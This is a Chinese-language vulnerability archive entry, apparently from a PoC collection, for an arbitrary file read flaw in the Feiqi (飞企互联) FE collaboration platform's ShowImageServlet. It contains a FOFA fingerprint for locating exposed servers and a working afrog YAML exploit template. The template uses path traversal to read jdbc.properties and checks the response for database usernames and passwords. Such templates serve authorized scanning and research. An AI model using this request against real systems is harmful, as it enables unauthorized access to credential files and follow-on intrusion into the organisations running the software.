---
title: 'feiqi-fe-showimageservlet-fileread: 飞企互联 FE业务协作平台 ShowImageServlet 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 飞企互联
product: 飞企互联FE业务协作平台ShowImageServlet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/feiqi-fe-showimageservlet-fileread.yaml
biupoc_url: https://poc.biu.life/ti/qIR-QHj0zTt7MNrG1D3u04TiQF9q_Rn1RhVgPnW0R7T3QmVo-diWqIGVR2vhcDxOV75KaWkCBv5G8fQiEDFtkal6PR96hWulRlnuUCLPsDr4yQGOtTyxQ-g8VlENz0wLDA5bqqBMEmoMmSfDGQMDjrMudTkMV1cCbbhSGsGz9-L2giZSxg
references:
- https://peiqi.wgpsec.org/wiki/webapp/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94%20FE%E4%B8%9A%E5%8A%A1%E5%8D%8F%E4%BD%9C%E5%B9%B3%E5%8F%B0%20ShowImageServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/luck-ying/Library-POC/blob/master/2023HW/2023.8.14/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94FE%E4%B8%9A%E5%8A%A1%E5%8D%8F%E4%BD%9C%E5%B9%B3%E5%8F%B0ShowImageServlet%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.py
- https://blog.csdn.net/wan___she__pi/article/details/137101523
- https://developer.cloud.tencent.com/article/2395082
- https://developer.baidu.com/article/details/2774271
- https://cn-sec.com/archives/2607217.html
- https://github.com/zan8in/pocwiki/blob/main/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94_FE_%E4%B8%9A%E5%8A%A1%E5%8D%8F%E4%BD%9C%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E5%8F%82%E6%95%B0%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E_.md
- https://cn-sec.com/archives/2666161.html
---

# feiqi-fe-showimageservlet-fileread: 飞企互联 FE业务协作平台 ShowImageServlet 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qIR-QHj0zTt7MNrG1D3u04TiQF9q_Rn1RhVgPnW0R7T3QmVo-diWqIGVR2vhcDxOV75KaWkCBv5G8fQiEDFtkal6PR96hWulRlnuUCLPsDr4yQGOtTyxQ-g8VlENz0wLDA5bqqBMEmoMmSfDGQMDjrMudTkMV1cCbbhSGsGz9-L2giZSxg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：飞企互联FE业务协作平台ShowImageServlet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

飞企互联 FE业务协作平台 ShowImageServlet 接口存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中敏感文件fofa: "flyrise.stopBackspace.js"

## PoC

```yaml
id: feiqi-fe-showimageservlet-fileread

info:
  name: 飞企互联 FE业务协作平台 ShowImageServlet 任意文件读取漏洞
  author: peiqi
  severity: high
  verified: true
  description: |-
    飞企互联 FE业务协作平台 ShowImageServlet 接口存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中敏感文件
    fofa: "flyrise.stopBackspace.js"
  reference:
    - https://peiqi.wgpsec.org/wiki/webapp/飞企互联/飞企互联%20FE业务协作平台%20ShowImageServlet%20任意文件读取漏洞.html
  tags: feiqi,fileread
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /servlet/ShowImageServlet?imagePath=../web/fe.war/WEB-INF/classes/jdbc.properties&print
    expression: response.status == 200 && response.body.bcontains(b'jdbc.user') && response.body.bcontains(b'jdbc.password')
expression: r0()
```

独立文件：[`pocs/2025/2025_feiqi-fe-showimageservlet-fileread-飞企互联-fe业务协作平台-showimageservlet-任意文件读取漏洞.yaml`](../../pocs/2025/2025_feiqi-fe-showimageservlet-fileread-飞企互联-fe业务协作平台-showimageservlet-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/feiqi-fe-showimageservlet-fileread.yaml
- https://peiqi.wgpsec.org/wiki/webapp/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94%20FE%E4%B8%9A%E5%8A%A1%E5%8D%8F%E4%BD%9C%E5%B9%B3%E5%8F%B0%20ShowImageServlet%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/luck-ying/Library-POC/blob/master/2023HW/2023.8.14/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94FE%E4%B8%9A%E5%8A%A1%E5%8D%8F%E4%BD%9C%E5%B9%B3%E5%8F%B0ShowImageServlet%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.py
- https://blog.csdn.net/wan___she__pi/article/details/137101523
- https://developer.cloud.tencent.com/article/2395082
- https://developer.baidu.com/article/details/2774271
- https://cn-sec.com/archives/2607217.html
- https://github.com/zan8in/pocwiki/blob/main/%E9%A3%9E%E4%BC%81%E4%BA%92%E8%81%94_FE_%E4%B8%9A%E5%8A%A1%E5%8D%8F%E4%BD%9C%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E5%8F%82%E6%95%B0%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E_.md
- https://cn-sec.com/archives/2666161.html
